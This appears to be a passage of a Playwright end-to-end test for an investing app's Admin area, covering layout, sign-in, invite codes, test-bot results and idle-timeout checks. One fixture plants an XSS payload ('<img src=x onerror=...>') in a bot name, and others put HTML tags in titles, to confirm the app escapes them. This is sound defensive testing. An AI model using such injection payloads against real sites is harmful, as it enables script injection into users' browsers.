                    await pg.wait_for_timeout(120)
                    assert await pg.evaluate("""() => {
                        const box = s => document.querySelector(s).getBoundingClientRect();
                        const g = box('.oauthBtn'), e = box('#em'), a = box('#go');
                        return document.documentElement.scrollWidth <= innerWidth + 1 &&
                            g.height >= 44 && a.height >= 44 && g.bottom <= box('.oauthOr').top &&
                            box('.oauthOr').bottom <= box('#f label').top + 1 &&
                            [g,e,a].every(b => Math.abs(b.left-e.left)<2 && Math.abs(b.width-e.width)<2 &&
                              b.left>=0 && b.right<=innerWidth+1) &&
                            box('footer.site').top >= box('#f').bottom - 1;
                    }"""), (page,width)
            await pg.set_viewport_size({"width":390, "height":844})
            print("Access layout OK",page,"light and dark across seven widths")

        # --- sign in with Google: only switched-on providers show; coming back with an error says what to do
        await pg.goto(B+"#signin"); await pg.wait_for_selector("[data-oauth=google]")
        assert await pg.locator("[data-oauth]").count() == 1, "only Google is switched on, so only Google should show"
        assert "Sign in with Google" in await pg.inner_text("#oauthbox")
        await pg.wait_for_selector("#splash", state="detached")
        assert not await pg.locator("#em, #pw").count(), "no autofill fields before choosing email"
        await pg.click("#useEmail")
        assert await pg.evaluate("document.activeElement.id === 'em'")
        assert await pg.get_attribute("#pw", "autocomplete") == "current-password"
        await check_access("signin")
        await pg.click("[data-oauth=google]"); await pg.wait_for_timeout(200)
        assert await pg.evaluate("window.__mockDB().lastOAuth.provider") == "google"
        await pg.goto(B+"#error=server_error&error_description=Database+error+saving+new+user"); await pg.wait_for_timeout(900)
        assert "invite code" in await pg.evaluate("[...document.querySelectorAll('.toast')].map(t=>t.textContent).join(' ')"), "a blocked Google sign-up should explain the invite code"
        assert pg.url.endswith("#signup") and await pg.locator("[data-oauth=google]").count() == 1
        await check_access("signup")
        await pg.screenshot(path=os.path.join(HERE, "phone_google_signup.png"))
        await pg.goto(B+"#signup"); await pg.wait_for_timeout(300)
        await pg.fill("#nm","Sam Owner"); await pg.fill("#em","owner@example.com"); await pg.fill("#st","California"); await pg.check("#adult"); await pg.fill("#pw","correcthorse1")
        await pg.click("#go"); await pg.wait_for_timeout(600)
        await pg.goto(B+"#code"); await pg.wait_for_timeout(700); await pg.fill("#c","123456"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(1000)
        await pg.goto(B+"#admin"); await pg.wait_for_timeout(1200); await pg.evaluate("document.querySelectorAll('details').forEach(d=>d.open=true)")
        assert await pg.locator("#tabs").is_hidden()
        assert await pg.locator("#workspaceLink").get_attribute("href") == "#home"
        for w in (320,375,390,430,844,1024,1440):
            await pg.set_viewport_size({"width":w, "height":844})
            assert await pg.evaluate("""() => [...document.querySelectorAll('.top,#atabs,#atabs button')].every(el=>el.scrollWidth<=el.clientWidth+1 && el.getBoundingClientRect().right<=innerWidth+1)"""), ("staff",w)
        await pg.set_viewport_size({"width":390,"height":844})
        await pg.click("#workspaceLink")
        await pg.wait_for_selector('#workspaceLink[href="#admin"]')
        await pg.click("#workspaceLink")
        await pg.wait_for_selector("#atabs")
        await pg.wait_for_timeout(1200)
        await pg.evaluate("document.querySelectorAll('details').forEach(d=>d.open=true)")
        # Seven sections in the desktop sidebar, four buttons and More on small screens.
        await pg.set_viewport_size({"width":1440,"height":900})
        await pg.wait_for_selector('#atabs[aria-orientation="vertical"]')
        assert await pg.locator("#atabs button:visible").count() == 7
        assert not await pg.locator('script[src="fun.js"]').count(), "fun.js should wait until an admin opens Fun"
        await pg.focus("#at-today")
        await pg.keyboard.press("ArrowDown")
        assert pg.url.endswith("#admin/clients") and await pg.evaluate("document.activeElement.id") == "at-clients"
        await pg.keyboard.press("End")
        assert pg.url.endswith("#admin/fun")
        await pg.select_option("#aJump",label="Find a client")
        assert await pg.evaluate("document.activeElement.id") == "cq"
        await at("today")
        await pg.evaluate("scrollTo(0,0)")
        await pg.screenshot(path=os.path.join(HERE, "admin_desktop.png"))
        await pg.set_viewport_size({"width":320,"height":844})
        await pg.wait_for_selector('#atabs[aria-orientation="horizontal"]')
        await pg.evaluate("document.getElementById('wla').open=false")
        await pg.select_option("#aJump",label="Waitlist")
        assert await pg.locator("#wla[open]").count() == 1 and pg.url.endswith("#admin/tools")
        assert await pg.evaluate("document.querySelector('#amore').scrollWidth <= document.querySelector('#amore').clientWidth + 1")
        await pg.evaluate("scrollTo(0,0)")
        await pg.screenshot(path=os.path.join(HERE, "admin_compact.png"))
        await at("bots")
        # All details are already open in the layout fixture.
        assert await pg.is_visible("#cmd")
        assert await pg.evaluate("document.documentElement.scrollWidth <= innerWidth"), "open Terminal should fit a narrow phone"
        await at("today")
        await pg.set_viewport_size({"width":390,"height":844})
        assert await pg.locator("#atabs [data-atab]").all_inner_texts() == ["Today", "Clients", "Bots", "More"], "four tabs on top (#287)"
        assert await pg.locator("#amore [data-atab]").count() == 4 and await pg.locator(".apane:not([hidden])").count() == 1, "Admin should show one tab at a time"
        assert await pg.locator("#amore").is_hidden(), "the More row shows only under More"
        await at("tools"); assert pg.url.endswith("#admin/tools") and await pg.locator("#amore").is_visible() and await pg.get_attribute("#at-more", "aria-selected") == "true", "Tools should sit under More, with its own address"
        await pg.click('#atabs [data-atab="today"]'); await pg.wait_for_timeout(150); await pg.click('#atabs [data-atab="more"]'); await pg.wait_for_timeout(150)
        assert pg.url.endswith("#admin/tools"), "More should reopen the last section used"
        await pg.focus("#at-more"); await pg.keyboard.press("ArrowLeft"); await pg.wait_for_timeout(150)
        assert pg.url.endswith("#admin/bots") and await pg.evaluate("document.activeElement.id") == "at-bots", "arrow keys should move between the top tabs"
        await pg.goto(B+"#admin/oversight"); await pg.wait_for_timeout(900)
        assert await pg.locator('[data-pane="oversight"]').is_visible() and await pg.get_attribute("#at-oversight", "aria-selected") == "true", "old links like #admin/oversight should still work"
        await pg.evaluate("document.querySelectorAll('details').forEach(d=>d.open=true)")
        await at("bots")
        assert await pg.evaluate("['tdel', 'trobdel'].every(id => document.getElementById(id).closest('.adanger'))") and "Accounts" in await pg.inner_text('[data-pane="bots"] .asplit h2'), "remove buttons should sit apart, and Portfolios reads Accounts"
        assert await pg.evaluate("[...document.querySelectorAll('[data-pane=bots] > *')].pop().id") == "termbox", "the Terminal goes last on Bots"
        await at("today"); assert await pg.evaluate("!!document.getElementById('kill').closest('.adanger')"), "Pause all trading should sit apart from everyday buttons"
        await pg.set_viewport_size({"width": 390, "height": 1700}); await at("tools"); await pg.evaluate("scrollTo(0, 0)")
        await pg.screenshot(path=os.path.join(HERE, "admin_more.png"), clip={"x": 0, "y": 0, "width": 390, "height": 560})
        await at("bots"); await pg.evaluate("document.querySelectorAll('[data-pane=bots] details').forEach(d => d.open = true)")
        await pg.locator('[data-pane="bots"] details:has(#tdel)').screenshot(path=os.path.join(HERE, "admin_danger.png"))
        await pg.set_viewport_size({"width": 390, "height": 844})
        print("SYSTEM:", (await pg.inner_text("#sys"))[:260].replace("\n"," | "))
        assert await pg.evaluate("problem({message: 'policy xyz blocked'}).includes('For staff: policy xyz blocked')"), "staff should see the real reason an action failed"
        await at("tools"); assert pg.url.endswith("#admin/tools"), "the address should keep the tab"
        await pg.fill("#nt","Markets closed Thursday for the holiday."); await pg.check("#na"); await pg.select_option("#nl","warn"); await pg.click("#ns"); await pg.wait_for_timeout(500)
        await pg.select_option("#smode","invite"); await pg.click("#ssave"); await pg.wait_for_timeout(500)
        await pg.fill("#inote","Jake"); await pg.fill("#iuses","1"); await pg.click("#imake"); await pg.wait_for_timeout(600)
        code = await pg.evaluate("window.__mockDB().invites[0].code"); print("INVITE:", code)
        assert await pg.locator(f'[data-tlink="{code}"]').count() == 1, "each live invite code needs a tester link"
        assert await pg.evaluate("c => testLink(c).endsWith('#test/' + c)", code) and "Where testers are" in await pg.inner_text("#betabox"), "staff should see how far testers get"
        print("SIGNUPS:", (await pg.inner_text("#signups"))[:200].replace("\n"," | "))
        await at("clients")
        # errors on someone's phone reach Admin without anything personal, once per page load, and add-ons are ignored (#435)
        await pg.evaluate("""() => { const e = new TypeError("bad value for jake@x.com \\"Jake Client\\" 12,345.67"); for (let i = 0; i < 3; i++) reportError(e);
          reportError(new Error("Failed to fetch")); reportError("from an add-on", "chrome-extension://abc/x.js", 3); }""")
        await pg.evaluate("Promise.reject(new RangeError('<b>late</b> problem')) && null"); await pg.wait_for_timeout(300)
        ae = await pg.evaluate("window.__mockDB().app_errors"); assert len(ae) == 2 and ae[0]["times"] == 1 and ae[0]["message"] == 'TypeError: bad value for [email] "..." #' and ae[0]["page"] == "admin", ae
        await pg.evaluate("renderProblems()"); await at("tools"); await pg.evaluate("document.querySelector('#apbox').closest('details').open = true"); await pg.wait_for_timeout(200)
        pt = await pg.inner_text("#apbox"); assert "<b>late</b> problem" in pt and "1 time" in pt and await pg.inner_text("#apb-s") == "2 to look at", pt
        await pg.locator("#apbox").screenshot(path=os.path.join(HERE, "admin_problems.png"))
        for n in (1, 2): await pg.click(f'[data-apfix="{n}"]'); await pg.wait_for_timeout(300)
        assert "No problems reported" in await pg.inner_text("#apbox"), "fixed problems leave the list"
        errs[:] = [x for x in errs if "late</b> problem" not in x]   # that one was on purpose
        await at("clients")
        async with pg.expect_download() as dl: await pg.click("#csv")
        d = await dl.value; path = await d.path(); print("CSV:", open(path).read().splitlines()[:2])
        await at("bots"); await pg.click("#tmake"); await pg.wait_for_timeout(500)
        assert "Strategy Lab" in await pg.inner_text("#labbox"); await pg.click("#tlab"); await pg.wait_for_timeout(500)
        assert await pg.evaluate("window.__mockDB().commands.some(c => c.value === 'tests:lab')"), "the Strategy Lab button should ask the bot to start it"
        TEAM = {"made": "2026-12-16T15:00+00:00", "repo": "sumba32/portfolio", "errors": [], "ideas_count": 1, "releases": [],
                "prs": [{"n": 243, "title": "Robot testers", "url": "https://github.com/x/pull/243", "who": "Sam's Claude", "status": "Needs an owner's OK"}],
                "waiting": [{"n": 243, "title": "Robot testers <b>", "url": "https://github.com/x/pull/243", "who": "Sam's Claude", "why": "Add the owner-approved label"}],
                "this_week": [], "queue": {"Codex": [{"n": 231, "title": "Homepage", "url": "https://github.com/x/issues/231", "who": "Codex"}]},
                "ideas": [{"n": 9, "title": "An idea", "url": "https://github.com/x/issues/9", "who": "Codex"}],
                "milestones": [{"title": "Testing phase", "url": "https://github.com/x/milestone/1", "open": 3, "closed": 1, "due": "2027-03-31", "about": ""}],
                "shipped": [{"n": 228, "title": "Lower liability", "url": "https://github.com/x/pull/228", "when": "2026-12-16", "who": "Sam's Claude"}],
                "clashes": [{"a": {"n": 237, "title": "Homepage preview <i>", "url": "https://github.com/x/pull/237", "who": "Codex"},
                             "b": {"n": 241, "title": "Steady paycheck", "url": "https://github.com/x/pull/241", "who": "Ethan's Claude"},
                             "file": "index.html", "where": ["payday()"]}],
                "landed": [{"n": 388, "title": "Theme switch <i>", "url": "https://github.com/x/pull/388", "who": "Ethan's Claude", "percent": 97, "left": ["bot/tests_app/app_test.py"]}],
                "quiet": [{"n": 239, "title": "Polish layouts", "url": "https://github.com/x/issues/239", "who": "Codex", "days": 3}]}
        await pg.route("**/team.json*", lambda route: route.fulfill(status=200, content_type="application/json", body=json.dumps(dict(TEAM, shipped_total=1250))))
        await pg.select_option("#aJump",label="Owner approvals")
        assert await pg.is_visible("#reviewQueue") and "-label%3Aowner-approved" in await pg.get_attribute("#reviewQueue","href")
        await pg.wait_for_timeout(500)
        tb = await pg.inner_text("#teamb")
        assert "Waiting on you" in tb and "Needs an owner's OK" in tb and "Testing phase" in tb and "1 of 4 done" in tb and "Homepage" in tb, tb[:400]
        assert await pg.evaluate("!document.querySelector('#teamb b')") or "Robot testers <b>" in tb, "titles must be escaped"
        # worth a look (#152): two workers in the same part of a file, and a claimed job that went quiet
        assert "Worth a look" in tb and "both change payday() in index.html" in tb and "#237 Homepage preview <i>" in tb, tb[:900]
        assert "Polish layouts" in tb and "nothing new for 3 days" in tb, tb[:900]
        assert "Probably already live" in tb and "#388 Theme switch <i>" in tb and "97% of it is on main already. Check before closing: bot/tests_app/app_test.py" in tb, tb[:1200]   # (#413)
        await pg.locator("#teamb").screenshot(path=os.path.join(HERE, "admin_team.png"))
        assert await pg.evaluate("!document.querySelector('#teamb i')"), "clash titles must be escaped too"
        bot = await pg.inner_text("#teambot")
        assert "Trading bot:" in bot and ("last run" in bot or "a run is going now" in bot), bot
        await at("bots")
        await pg.evaluate("() => { const d = document.querySelector('#trob').closest('details'); if (d) d.open = true; }")
        await pg.click("#trob"); await pg.wait_for_timeout(400); await pg.click("#treport"); await pg.wait_for_timeout(400)
        vals = await pg.evaluate("window.__mockDB().commands.map(c => c.value)")
        assert "tests:robots" in vals and "tests:report" in vals, f"robot tester and report card buttons should ask the bot, got {vals}"
        await pg.evaluate("""() => { const S = window.__mockDB(); S.commands.push({id: S.seq++, portfolio_id: '_push_all', action: 'mode', value: JSON.stringify({title: 'Hello', body: 'x'}),
          status: 'refused', result: 'one message to all clients per day', requested_email: 'sam@x.com', requested_at: new Date().toISOString()}); localStorage.MOCKDB = JSON.stringify(S); }""")
        await at("today"); await at("bots"); await pg.wait_for_timeout(500); await pg.click("#cmdall"); await pg.wait_for_timeout(900)
        cm = await pg.inner_text("#ctl")
        assert "Recent commands" in cm and "Add 20 robot testers" in cm and "Message to every client: Hello" in cm and "Not done" in cm, cm[:600]
        assert "tests:robots" not in cm and '{"title"' not in cm, "commands should read in plain words, not code"
        await pg.click("#cmdall"); await pg.wait_for_timeout(700)
        assert "Only this account" not in await pg.inner_text("#ctl"), "the toggle should switch back to this account"
        await pg.evaluate("() => { const S = window.__mockDB(); S.commands = S.commands.filter(c => c.portfolio_id !== '_push_all'); localStorage.MOCKDB = JSON.stringify(S); }")
        await pg.evaluate("""() => { const S = window.__mockDB(), snap = JSON.parse(JSON.stringify(window.__SNAP));
          snap.plan.equity = 104000; snap.start = {date: '2026-12-16', equity: 100000}; snap.log = ['   Trend rule: VXUS is below its 10-month average, so World stocks (30%) waits in Bonds.'];
          S.portfolios.push({id: 'test_lab_trend', label: 'Lab: trend rule', is_demo: false, client: null, snapshot: snap, heartbeat: new Date().toISOString(), updated_at: new Date().toISOString()}); localStorage.setItem('MOCKDB', JSON.stringify(S)); }""")
        # Admin -> Bots -> Test results (#287): every test bot in one list, best to worst, and a one-line summary on Today
        await pg.evaluate("""() => { const S = window.__mockDB(), now = new Date().toISOString(), days = (n, a, b) => Array.from({length: n}, (_, i) => ({date: 'd' + i, bot: a + i, twin: b + i}));
          S.portfolios.find(p => p.id === 'test_lab_trend').snapshot.deposits = 100000;
          const add = (id, label, snap) => S.portfolios.push({id, label, is_demo: false, client: null, snapshot: snap, heartbeat: now, updated_at: now});
          add('test_young_saver', 'Test: Young saver', {plan: {equity: 10250, status: 'nothing to do'}, deposits: 10000, control: 'auto', growth: days(65, 1, 1), start: {date: '2026-09-01', equity: 10000},
            twin: days(65, 10100, 10000).concat([{date: 'last', bot: 10250, twin: 10168}]), trades: [{time: '2026-12-01T07:16:00', side: 'buy', symbol: 'VTI', dollars: '250', reason: 'Invest cash: US stocks is underweight'}]});
          // a robot that took money out: profit is worth now minus what's still put in ($400,000 less two $2,000 paychecks)
          add('test_robot_retiree_paycheck', 'Robot: Retiree taking $2,000 a month', {plan: {equity: 401000, status: 'pending approval', orders: [{}, {}]}, deposits: 396000, control: 'approve', paused: true, growth: days(3, 1, 1), twin: days(3, 400000, 400000)});
          add('test_robot_barber', 'Robot: Barber <img src=x onerror="window.__pwned3=1">', {plan: {equity: 6510, status: 'blocked', blocked: ['Prices disagree today']}, deposits: 6420, control: 'approve', growth: days(2, 1, 1), twin: days(2, 6400, 6400)});
          add('test_empty', 'Test: Not started', {});
          localStorage.setItem('MOCKDB', JSON.stringify(S)); }""")
        async def refresh():   # the "All accounts" toggle reloads Admin's data, like the 20-second refresh does
            for _ in range(2): await pg.click("#cmdall"); await pg.wait_for_timeout(400)
        await at("bots"); await refresh()
        tr = await pg.inner_text("#tres")
        assert "4 test bots put in $512,420. Worth $521,760 now: +$9,340 (+1.8%). 4 are up. 1 more hasn't invested yet." in tr, tr[:600]
        names = await pg.evaluate("[...document.querySelectorAll('#tres .tbname')].map(b => b.textContent)")
        assert [n.split(" <")[0] for n in names] == ["Lab: trend rule", "Test: Young saver", "Robot: Barber", "Robot: Retiree taking $2,000 a month", "Test: Not started"], names
        assert "+$5,000 (+1.3%)" in tr and "+$90 (+1.4%)" in tr, "profit = worth now minus the money put in, withdrawals included: " + tr[:900]
        assert "Too early to tell (day 3 of 60)" in tr and "+0.8%" in tr and "Starts after its first check" in tr and "no money in yet" in tr, tr[:1200]
        assert "paused" in tr and "Safety hold: Prices disagree today" in tr, "show safety holds separately from late check-ins"
        assert not await pg.locator("#tres img").count() and not await pg.evaluate("window.__pwned3"), "bot names must be escaped"
        await pg.click('#tres [data-tfk="robots"]'); await pg.wait_for_timeout(150)
        tr = await pg.inner_text("#tres")
        assert "2 robots put in $402,420. Worth $407,510 now: +$5,090 (+1.3%). 2 are up." in tr and "Young saver" not in tr and "Lab:" not in tr, tr[:600]
        assert await pg.evaluate("document.activeElement.dataset.tfk") == "robots", "focus should stay on the button just pressed"
        await pg.click('#tres [data-tfk="clients"]'); await pg.wait_for_timeout(150)
        tr = await pg.inner_text("#tres")
        assert "1 test client put in $10,000. Worth $10,250 now: +$250 (+2.5%). 1 is up. 1 more hasn't invested yet." in tr and "Robot:" not in tr, tr[:600]
        await pg.click('#tres [data-tfk="lab"]'); await pg.wait_for_timeout(150)
        tr = await pg.inner_text("#tres"); assert "1 Strategy Lab account put in $100,000. Worth $104,000 now: +$4,000 (+4.0%). 1 is up." in tr, tr[:600]
        await pg.click('#tres [data-tfk="all"]'); await pg.wait_for_timeout(150)
        await pg.click('#tres [data-tb="test_young_saver"]'); await pg.wait_for_timeout(150)
        det = await pg.inner_text("#tres .tdetail")
        assert "Now: On plan. Nothing to trade." in det and "Autopilot" in det and "Bought $250 VTI" in det and "Against doing nothing so far: +0.8%." in det, det
        assert await pg.locator("#tres .tdetail svg.tspark polyline").count() == 2, "tapping a bot should show its chart against doing nothing"
        assert await pg.get_attribute('#tres [data-tb="test_young_saver"]', "aria-expanded") == "true"
        await refresh()
        assert await pg.locator("#tres .tdetail").count() == 1, "the open bot should stay open when Admin refreshes"
        await pg.click('#tres [data-tctl="test_young_saver"]'); await pg.wait_for_timeout(400)
        assert "Controls: Test: Young saver" in await pg.inner_text("#ctl"), "Open its controls should pick that bot in Controls"
        await pg.click('#tres [data-tb="test_robot_retiree_paycheck"]'); await pg.wait_for_timeout(150)
        det = await pg.inner_text("#tres .tdetail")
        assert "Paused: it won't trade until it's resumed." in det and "too early to tell (day 3 of 60)" in det and "No trades yet." in det, det
        theme0 = await pg.evaluate("document.documentElement.dataset.theme")
        for theme in ("light", "dark"):
            await pg.evaluate("v => {document.documentElement.dataset.theme=v}", theme)
            for width in (320, 375, 430, 1024):
                await pg.set_viewport_size({"width": width, "height": 844})
                assert await pg.evaluate("""() => { const box = document.querySelector('#tres'), wrap = box.querySelector('div[style*=overflow]'), hid = getComputedStyle(box.querySelector('.topt')).display === 'none';
                    return box.scrollWidth <= box.clientWidth + 1 && wrap.scrollWidth <= wrap.clientWidth + 1 && hid === (innerWidth <= 560); }"""), ("test results should fit, phones show fewer columns", theme, width)
            await pg.set_viewport_size({"width": 375, "height": 2200}); await pg.evaluate("scrollTo(0, 0)")   # tall, so the sticky tab bar stays out of the picture
            await pg.locator("#tres").screenshot(path=os.path.join(HERE, f"admin_tests_{theme}.png"))
        await pg.set_viewport_size({"width": 1100, "height": 1400}); await pg.evaluate("scrollTo(0, 0)")
        await pg.locator("#tres").screenshot(path=os.path.join(HERE, "admin_tests_wide.png"))
        await pg.evaluate("v => {if(v) document.documentElement.dataset.theme=v; else delete document.documentElement.dataset.theme}", theme0)
        await pg.set_viewport_size({"width": 390, "height": 844})
        await at("today"); ts = await pg.inner_text("#tsum"); await pg.locator("#tsum").screenshot(path=os.path.join(HERE, "admin_tests_today.png"))
        assert "Test bots (practice money): +$9,340 (+1.8%) on $512,420 put in. 4 are up." in ts, ts
        await pg.click("#tsumgo"); await pg.wait_for_timeout(500)
        assert await pg.get_attribute('[data-atab="bots"]', "aria-selected") == "true" and await pg.locator("#tres").is_visible(), "See test results should open Bots"
        print("TESTCMD:", await pg.evaluate("window.__mockDB().commands.map(c=>c.portfolio_id+' '+c.action+' '+(c.value||'')).join(', ')"))
        # Admin -> Fun (#492): its own file, fetched on first use; the league, a boss fight, the launch button and the secret codes.
        # Nothing here may send a command to the bots.
        await pg.evaluate("""() => { const S = window.__mockDB(), now = new Date().toISOString(), t0 = Date.now();
          const days = Array.from({length: 30}, (_, i) => new Date(t0 - (29 - i) * 864e5)).filter(d => d.getUTCDay() % 6).map(d => d.toISOString().slice(0, 10));
          S.funKeep = JSON.stringify(S.portfolios); S.funCmds = S.commands.length;
          ['Rideshare driver', 'Electrician apprentice', 'Roofer (seasonal)', 'Musician (lumpy gigs)', 'Nervous first-timer', 'Big saver', 'Busy, rarely answers', 'Bartender (tips)'].forEach((n, k) => S.portfolios.push({id: 'test_robot_fun' + k, label: 'Robot: ' + n, is_demo: false, client: null, heartbeat: now, updated_at: now,
            snapshot: {plan: {equity: 1000}, deposits: 1000, control: 'auto', growth: days.map((date, i) => ({date, bot: 1, spy: i < 8 ? 1 + i * .002 : 1 - .06 * Math.sin((i - 8) / 14)})), twin: days.map((date, i) => ({date, bot: 1000 + i * (k - 3), twin: 1000})), trades: days.slice(-4 - k).map(d => ({time: d + 'T07:16:00', side: 'buy', symbol: 'VTI', dollars: '50'}))}}));
          localStorage.MOCKDB = JSON.stringify(S); }""")
        await at("bots"); await refresh(); await at("fun"); await pg.wait_for_selector(".fgame")
        assert pg.url.endswith("#admin/fun") and await pg.locator('script[src="fun.js"]').count() == 1
        assert await pg.locator(".fgame").count() == 5, "10 robots play 5 games a week"
        fr = await pg.evaluate("[...document.querySelectorAll('.fgame .fside b')].map(b => b.textContent)"); assert len(set(fr)) == 10, fr
        assert not await pg.locator("#flg img").count() and not await pg.evaluate("window.__pwned3"), "robot names must be escaped"
        for n in range(5): await pg.locator('.fdraft button[aria-pressed="false"]:not(:disabled)').first.click(); await pg.wait_for_timeout(60)
        assert await pg.locator('.fdraft button[aria-pressed="true"]').count() == 5 and not await pg.locator('.fdraft button[aria-pressed="false"]:not(:disabled)').count(), "five picks, then the draft is full"
        await pg.fill("#fname", "<b>Bull & Co</b>"); await pg.press("#fname", "Tab"); await pg.wait_for_timeout(900)
        saved = await pg.evaluate("window.__mockDB().client_data.map(r => r.data && r.data.league).filter(Boolean)"); assert len(saved) == 1 and len(saved[0]["picks"]) == 5 and saved[0]["name"] == "<b>Bull & Co</b>", saved
        await at("bots"); await refresh(); await at("fun"); lg = await pg.inner_text("#flg"); assert "<b>Bull & Co</b>" in lg and "The House" in lg and "Your record: 0 won, 0 lost" in lg and await pg.locator(".fteam li").count() == 10, lg[:700]
        total = await pg.evaluate("[...document.querySelectorAll('.fteam')].map(t => [+t.querySelector('.big').textContent, [...t.querySelectorAll('li b')].reduce((a, b) => a + +b.textContent, 0)])"); assert all(abs(a - b) < .06 for a, b in total), total
        assert "is here. The market is" in await pg.inner_text("#fbt"), await pg.inner_text("#fbt")
        await pg.click('[data-fb="2020"]'); await pg.click("#fpanic"); assert "sold before anything happened" in await pg.inner_text("#fbt")
        await pg.click("#fhold"); await pg.click("#fhold"); await pg.wait_for_timeout(7500)
        assert "You win. August 2020" in await pg.inner_text("#fbt") and "It fell 19% on the way, and it took 7 months" in await pg.inner_text("#fbt"), await pg.inner_text("#fbt")
        await pg.click("#fquit"); assert await pg.locator("[data-fb]").count() == 3
        assert await pg.is_disabled("#flb"); await pg.click("#flc"); await pg.wait_for_timeout(600); await pg.fill("#flw", "Test <i>launch</i>"); await pg.click("#flb"); await pg.wait_for_timeout(700)
        assert await pg.locator("dialog.ffx[open]").count() == 1 and await pg.inner_text("dialog.ffx p") in "54"
        await pg.keyboard.press("Escape"); await pg.wait_for_timeout(200); assert not await pg.locator("dialog.ffx").count() and await pg.is_disabled("#flb"), "Esc closes it, and the cover goes back down"
        for w in (320, 390, 1100):
            await pg.set_viewport_size({"width": w, "height": 844}); await pg.wait_for_timeout(150)
            assert await pg.evaluate("document.documentElement.scrollWidth <= innerWidth"), ("Fun should fit", w)
        await pg.set_viewport_size({"width": 390, "height": 844}); 
        was = await pg.evaluate("document.documentElement.dataset.theme")
        for th in ("dark", "light"):
            await pg.evaluate("t => document.documentElement.dataset.theme = t", th); await pg.wait_for_timeout(300); bad = await pg.evaluate(A11Y_JS); assert not bad, ("Fun is hard to read", th, bad)
        await pg.evaluate("t => document.documentElement.dataset.theme = t", was)
        await at("bots")
        await pg.evaluate("() => { const d = document.querySelector('#termbox'); if (d) d.open = true; }")
        for secret in ("matrix", "party"):
            await pg.fill("#cmd", secret); await pg.press("#cmd", "Enter"); await pg.wait_for_timeout(500)
            assert await pg.locator("dialog.ffx[open]").count() == 1, secret
            await pg.click("dialog.ffx button"); await pg.wait_for_timeout(150); assert not await pg.locator("dialog.ffx").count(), secret
        await pg.fill("#cmd", "ethan"); await pg.press("#cmd", "Enter"); await pg.wait_for_timeout(150); assert "Ethan" in (await pg.inner_text("#out")).split("ops> ethan")[-1]
        await pg.fill("#cmd", "constructor"); await pg.press("#cmd", "Enter"); await pg.wait_for_timeout(150); assert "unknown command" in (await pg.inner_text("#out")).split("ops> constructor")[-1]
        assert await pg.evaluate("(() => { const S = window.__mockDB(); return S.commands.length === S.funCmds; })()"), "nothing in Fun may send a command"
        # Founders edition: black and gold everywhere for admins, with a switch in Profile to see the app the way clients do
        gold = "[document.documentElement.dataset.founder || '', getComputedStyle(document.documentElement).getPropertyValue('--bg').trim(), document.querySelectorAll('#fcard').length]"
        await at("today"); assert (await pg.evaluate(gold))[::2] == ["1", 1] and (await pg.evaluate(gold))[1] in ("#0a0805", "#faf6ec"), await pg.evaluate(gold)
        fc = await pg.inner_text("#fcard"); assert "Owner, Ellesmont" in fc and "days building" in fc and "You built this." in fc and "1,250" in fc, fc
        await a11y_both(); await at("fun"); assert await pg.get_attribute("#flook", "aria-pressed") == "true"
        await pg.click("#flook"); assert (await pg.evaluate(gold))[::2] == ["", 0] and (await pg.evaluate(gold))[1] in ("#050b1c", "#f6f8fd"), "off shows the colors clients get"
        await pg.reload(); await pg.wait_for_selector("#flook"); await pg.wait_for_timeout(800); assert (await pg.evaluate(gold))[::2] == ["", 0], "off should stick"
        await pg.click("#flook"); assert (await pg.evaluate(gold))[::2] == ["1", 1]
        # admins get their own loading screen on this device; it goes back to the normal one once they sign out
        await pg.evaluate("sessionStorage.removeItem('ksIntro')"); await pg.reload(wait_until="domcontentloaded"); await pg.wait_for_timeout(700)
        assert await pg.evaluate("(() => { const e = document.querySelector('#splash'); return e.matches('.film.staff') && e.querySelector('.elName').textContent === 'EllesmontControl room'; })()"), "admins should get their own loading screen"
        await pg.wait_for_selector("#splash", state="detached", timeout=9000); await pg.wait_for_selector(".admin")
        await pg.evaluate("() => { const S = window.__mockDB(); S.portfolios = JSON.parse(S.funKeep); delete S.funKeep; delete S.funCmds; localStorage.MOCKDB = JSON.stringify(S); }"); await pg.reload(); await pg.wait_for_selector(".admin"); await pg.wait_for_timeout(1500)
        await pg.evaluate("document.querySelectorAll('details').forEach(d=>d.open=true)")
        await at("today"); await pg.click("#kill"); await pg.wait_for_timeout(500)
        await at("bots"); await pg.fill("#cmd","health"); await pg.press("#cmd","Enter"); await pg.wait_for_timeout(300)
        print("TERM:", (await pg.inner_text("#out"))[-260:].replace("\n"," | "))
        await at("today"); await pg.screenshot(path=os.path.join(HERE, "admin1.png"), full_page=True)
        # A fresh deployment must restore an active session but respect a real idle timeout.
        await pg.reload(wait_until="networkidle")
        await pg.wait_for_selector(".admin")
        # 30+ idle minutes: staff stay signed in, but Admin asks for the 2-step code again (a refresh doesn't skip it)
        idle = """m => { const key = "ballastline.activity.v1", t = JSON.parse(localStorage.getItem(key)); t.at = Date.now() - m * 60000; localStorage.setItem(key, JSON.stringify(t)); }"""
        await pg.evaluate(idle, 31)
        await pg.reload(wait_until="networkidle"); await pg.wait_for_timeout(1200)
        assert "#code" in pg.url and await pg.locator("#c").count() == 1, "after 30 idle minutes, Admin should ask for the 2-step code: " + pg.url
        assert "30 minutes without activity" in await pg.inner_text("main") and await pg.evaluate("!!window.__mockDB().session"), "staff should still be signed in, with the reason shown"
        await pg.goto(B+"#admin"); await pg.wait_for_timeout(600)
        assert "#code" in pg.url, "Admin must stay locked until the code is entered"
        await pg.reload(wait_until="networkidle"); await pg.wait_for_timeout(1000)
        assert "#code" in pg.url, "a refresh must not skip the code"
        await pg.fill("#c", "123456"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(1200)
        assert "#admin" in pg.url and await pg.locator(".admin").count() == 1, "the code should open Admin again"
        # Admin left open for 30+ minutes closes itself and asks for the code (no refresh needed)
        await pg.evaluate("(() => { const real = Date.now; Date.now = () => real() + 31 * 60000; document.dispatchEvent(new Event('visibilitychange')); Date.now = real; })()"); await pg.wait_for_timeout(1000)
        assert "#code" in pg.url and await pg.locator(".admin").count() == 0, "an idle Admin screen should close and ask for the code"
        await pg.fill("#c", "123456"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(1200)
        assert "#admin" in pg.url, "the code should open Admin again"
        # Even a recently active Admin needs a fresh code after two hours.
        await pg.evaluate("""() => { const k = 'ballastline.staffcode.v1', proof = JSON.parse(localStorage.getItem(k));
          proof.at = Date.now() - 121*60000; localStorage.setItem(k,JSON.stringify(proof));
          document.dispatchEvent(new Event('visibilitychange')); }""")
        await pg.wait_for_selector("#c")
        assert "every 2 hours" in await pg.inner_text("main")
